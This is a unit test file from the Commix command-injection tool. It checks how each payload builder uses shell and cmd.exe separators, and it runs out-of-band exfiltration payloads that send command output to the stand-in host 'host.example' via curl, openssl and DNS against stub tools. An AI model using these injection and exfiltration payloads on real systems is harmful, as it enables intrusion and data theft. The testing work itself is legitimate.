#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2026 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import os
import shutil
import subprocess
import tempfile
import unittest

from tests._testutils import posix_families, windows_families, FAMILIES
from tests.test_payloads import builders, argument_for
from src.utils import settings
from src.core.techniques.oob import oob_payloads
from src.core.techniques.tempfile_based import tfb_payloads
from src.core.controller import checks

SEPARATORS = (";", "&", "&&", "|", "||", settings.END_LINE.LF)

"""
Windows payloads whose '|' or '||' chains two commands with '&': one pipe runs one command, and no
form built from a pipe alone sequences a write before a read. Named, not hidden, so each stays visible.
"""
WINDOWS_PIPE_CHAINS_WITH_AMPERSAND = {
  ("tb_payloads", "get_char", "|"), ("tb_payloads", "get_char", "||"),
  ("tfb_payloads", "cmd_execution", "|"), ("tfb_payloads", "cmd_execution", "||"),
  ("tfb_payloads", "cmd_execution_alter_interpreter", "|"),
  ("tfb_payloads", "cmd_execution_alter_interpreter", "||"),
  ("tfb_payloads", "decision", "|"), ("tfb_payloads", "decision", "||"),
  ("tfb_payloads", "decision_alter_interpreter", "|"), ("tfb_payloads", "decision_alter_interpreter", "||"),
  ("tfb_payloads", "oracle_decision", "||"),
}

"""
The Windows curl exfiltration pipes the command's output into curl, and nothing on a cmd.exe target
can hand curl a file in its place that this check can see work. Named until one can be verified.
"""
WINDOWS_CURL_EXFILTRATION = {("oob_payloads", "exfiltrate[curl]", "&"), ("oob_payloads", "exfiltrate[curl]", "&&")}

class TheLexerReadsEachFamilyForWhatItIs(unittest.TestCase):
  """
  A separator is a family only where a shell or cmd.exe reads it as one. Counting characters would
  call a '&' in quotes, in arithmetic or in a redirection a command separator, and miss one that a
  child shell or a cmd.exe child reads.
  """
  def test_a_semicolon_chains_commands(self):
    self.assertEqual({"semicolon"}, posix_families("echo a;echo b"))

  def test_a_double_ampersand_is_the_ampersand_family(self):
    self.assertEqual({"ampersand"}, posix_families("echo a&&echo b"))

  def test_quoted_text_carries_no_separator(self):
    self.assertEqual(set(), posix_families("echo 'a;b|c'"))
    self.assertEqual(set(), posix_families('echo "a|b"'))

  def test_arithmetic_operators_are_not_separators(self):
    self.assertEqual(set(), posix_families("echo $((1&&2))"))

  def test_a_redirected_descriptor_is_not_a_separator(self):
    self.assertEqual(set(), posix_families("echo x>&2"))

  def test_a_comment_is_not_a_separator(self):
    self.assertEqual(set(), posix_families("echo a #;b"))

  def test_a_command_substitution_is_read_inside_double_quotes(self):
    self.assertEqual({"pipe"}, posix_families('echo "$(a|b)"'))

  def test_a_child_shell_script_is_read_as_shell(self):
    self.assertEqual({"semicolon"}, posix_families("sh -c 'a;b'"))
    self.assertEqual({"ampersand"}, posix_families("xargs sh -c 'a&&b' {}"))

  def test_a_newline_and_a_pipe_are_their_own_families(self):
    self.assertEqual({"newline"}, posix_families("a\nb"))
    self.assertEqual({"pipe"}, posix_families("a||b"))

  def test_cmd_semicolon_is_never_a_separator(self):
    self.assertEqual(set(), windows_families("dir;dir"))

  def test_cmd_caret_escapes_an_ampersand(self):
    self.assertEqual(set(), windows_families("dir^&dir"))

  def test_cmd_quoted_child_command_is_read(self):
    self.assertEqual({"ampersand"}, windows_families('cmd /c "dir&dir"'))
    self.assertEqual(set(), windows_families('echo "a&b"'))

  def test_a_for_f_clause_command_is_read(self):
    clause = "for /f \"tokens=* eol=\" %i in ('cmd /c \"dir&dir\"') do @set /p=x"
    self.assertEqual({"ampersand"}, windows_families(clause))

class EveryBuilderCarriesOnlyItsOwnFamily(unittest.TestCase):
  """
  Every payload builder, under each separator, in both substitutions and on both platforms. A payload
  built on one family carries no other: a sink that passes only the separator under test must still
  run all of it. The named exceptions are the exact set that still does not, and must stay exact.
  """
  def setUp(self):
    self._os = settings.TARGET_OS
    self._sub = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)

  def tearDown(self):
    settings.TARGET_OS = self._os
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._sub

  def _families(self, payload, target_os):
    return windows_families(payload) if target_os == settings.OS.WINDOWS else posix_families(payload)

  def _check(self, observed, offenders, name, separator, target_os, payload):
    extra = self._families(payload, target_os) - {FAMILIES[separator]}
    if not extra:
      return
    key = (name[0], name[1], separator)
    if target_os == settings.OS.WINDOWS and key in WINDOWS_PIPE_CHAINS_WITH_AMPERSAND and extra == {"ampersand"}:
      observed.add(key)
      return
    offenders.append(name[0] + "." + name[1] + " adds " + ",".join(sorted(extra)) + " under " +
                     repr(separator) + " on " + target_os)

  def test_no_builder_carries_another_family(self):
    offenders, observed = [], set()
    for substitution in (settings.NESTING_SUBSTITUTION, (settings.BACKTICK_SUBSTITUTION, settings.BACKTICK_SUBSTITUTION)):
      for target_os in (settings.OS.UNIX, settings.OS.WINDOWS):
        settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = substitution
        settings.TARGET_OS = target_os
        for module_name, name, function, parameters in builders():
          for separator in SEPARATORS:
            try:
              payload = function(separator, *[argument_for(_) for _ in parameters[1:]])
            except Exception:
              continue
            if isinstance(payload, str) and payload:
              self._check(observed, offenders, (module_name, name), separator, target_os, payload)
        for separator in SEPARATORS:
          payload = tfb_payloads.oracle_decision(separator, "MARKER", 6, "out.txt")
          if payload:
            self._check(observed, offenders, ("tfb_payloads", "oracle_decision"), separator, target_os, payload)
    self.assertEqual([], offenders)
    self.assertEqual(WINDOWS_PIPE_CHAINS_WITH_AMPERSAND, observed)

  def test_no_oob_payload_carries_another_family(self):
    offenders, observed = [], set()
    for target_os, transports in ((settings.OS.UNIX, oob_payloads.UNIX_TRANSPORTS),
                                  (settings.OS.WINDOWS, oob_payloads.WINDOWS_TRANSPORTS)):
      settings.TARGET_OS = target_os
      for transport in transports:
        for separator in SEPARATORS:
          # A separator cmd.exe does not read is never built on a Windows target, so it is not checked there.
          if target_os == settings.OS.WINDOWS and checks.windows_separator(separator) is None:
            continue
          for label, payload in (("decision", oob_payloads.decision(separator, transport, "host.example")),
                                 ("exfiltrate[" + transport + "]",
                                  oob_payloads.exfiltrate(separator, transport, "host.example", "echo Hello"))):
            if not payload:
              continue
            extra = self._families(payload, target_os) - {FAMILIES[separator]}
            if not extra:
              continue
            key = ("oob_payloads", label, separator)
            if target_os == settings.OS.WINDOWS and key in WINDOWS_CURL_EXFILTRATION and extra == {"pipe"}:
              observed.add(key)
              continue
            offenders.append(label + " adds " + ",".join(sorted(extra)) + " under " + repr(separator) +
                             " on " + target_os)
    self.assertEqual([], offenders)
    self.assertEqual(WINDOWS_CURL_EXFILTRATION, observed)

  def test_the_pipe_form_of_a_builder_is_unchanged_by_the_family_rule(self):
    # The pipe family keeps its pipes: changing it would leave the sink free to split the payload.
    settings.TARGET_OS = settings.OS.UNIX
    self.assertIn("|", oob_payloads.exfiltrate("|", "curl", "host.example", "echo Hello"))

class OobPayloadsRunUnderAShell(unittest.TestCase):
  """
  Each Unix form is run by 'sh' against a stand-in for the tool it names, which records what it was
  given. A payload that holds together under one family must deliver the same output under each.
  """
  def setUp(self):
    if os.name == "nt" or not os.path.exists("/bin/sh"):
      self.skipTest("needs a POSIX shell")
    self._os = settings.TARGET_OS
    self._scheme = settings.OOB_SCHEME
    self._port = settings.OOB_PORT
    settings.TARGET_OS = settings.OS.UNIX
    self.directory = tempfile.mkdtemp()
    self.stubs = os.path.join(self.directory, "stubs")
    os.mkdir(self.stubs)
    self._stub("openssl", "cat >> \"$OOB_LOG/openssl.log\"")
    self._stub("nslookup", "printf '%s\\n' \"$1\" >> \"$OOB_LOG/nslookup.log\"")
    for tool in ("getent", "host", "ping"):
      self._stub(tool, "exit 1")

  def tearDown(self):
    settings.TARGET_OS = self._os
    settings.OOB_SCHEME = self._scheme
    settings.OOB_PORT = self._port
    shutil.rmtree(self.directory, ignore_errors=True)

  def _stub(self, name, body):
    path = os.path.join(self.stubs, name)
    with open(path, "w") as handle:
      handle.write("#!/bin/sh\n" + body + "\n")
    os.chmod(path, 0o755)

  def _run(self, command):
    env = dict(os.environ, PATH=self.stubs + os.pathsep + os.environ.get("PATH", ""), OOB_LOG=self.directory)
    return subprocess.run(["/bin/sh", "-c", command], env=env, stdout=subprocess.PIPE,
                          stderr=subprocess.PIPE, timeout=30)

  def _forget(self, name):
    # A fresh log for each case, so one run's output is never read as another's.
    path = os.path.join(self.directory, name)
    if os.path.exists(path):
      os.remove(path)

  def _logged(self, name):
    path = os.path.join(self.directory, name)
    if not os.path.exists(path):
      return b""
    with open(path, "rb") as handle:
      return handle.read()

  def test_openssl_sends_the_output_with_a_length_that_matches_it(self):
    settings.OOB_SCHEME, settings.OOB_PORT = "http", 80
    for separator in (";", "&", "&&", "|", settings.END_LINE.LF):
      self._forget("openssl.log")
      self._run(oob_payloads.exfil_command("openssl", "host.example", "echo hi", separator=separator))
      request = self._logged("openssl.log")
      head, _, body = request.partition(b"\r\n\r\n")
      self.assertTrue(head.startswith(b"POST / HTTP/1.0"), repr(separator))
      # The pipe form takes its output through a variable, which drops the trailing break as it always did.
      self.assertIn(body, (b"hi", b"hi\n"), repr(separator))
      self.assertIn(b"Content-Length: " + str(len(body)).encode(), head, repr(separator))

  def test_dns_lookups_carry_the_output_in_order(self):
    for separator in (";", "&", "&&", "|", settings.END_LINE.LF):
      self._forget("nslookup.log")
      self._run(oob_payloads.exfil_command("dns", "host.example", "echo hi", separator=separator))
      labels = self._logged("nslookup.log").decode().split()
      chunks = {}
      for label in labels:
        parts = label[:-len(".host.example")].split(".")
        chunks[int(parts[0].split("-")[0])] = parts[1]
      self.assertEqual("hi", oob_payloads.decode_dns_output(chunks), repr(separator))

class TheUnixFileWriteRunsWhole(unittest.TestCase):
  """
  A file write built on each separator runs under 'sh' as one command and writes its marker.
  """
  def setUp(self):
    self._os = settings.TARGET_OS
    self._sub = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)

  def tearDown(self):
    settings.TARGET_OS = self._os
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._sub

  def test_the_unix_file_write_runs_under_sh_and_holds_the_marker(self):
    """
    The Python statements of a file write are split by carriage returns, which a shell reads as
    characters of the program rather than as a line break of the command - so the write runs whole.
    """
    import tempfile
    from src.core.techniques.tempfile_based import tfb_payloads
    settings.TARGET_OS = settings.OS.UNIX
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    for separator in (";", "&", "|"):
      with tempfile.TemporaryDirectory() as directory:
        payload = tfb_payloads.decision_alter_interpreter(separator, 1, "MARKER", "out.txt", 0, "GET")
        # Output captured through a pipe, as a target's shell hands it back - with stdout discarded
        # instead, the '&' form wrote no file here, which this test does not account for.
        subprocess.run(["sh", "-c", "true" + payload], cwd=directory, stdout=subprocess.PIPE,
                       stderr=subprocess.PIPE)
        self.assertTrue(os.path.exists(os.path.join(directory, "out.txt")), "under " + repr(separator))
        with open(os.path.join(directory, "out.txt")) as written:
          self.assertEqual("MARKER", written.read(), "under " + repr(separator))

if __name__ == "__main__":
  unittest.main()
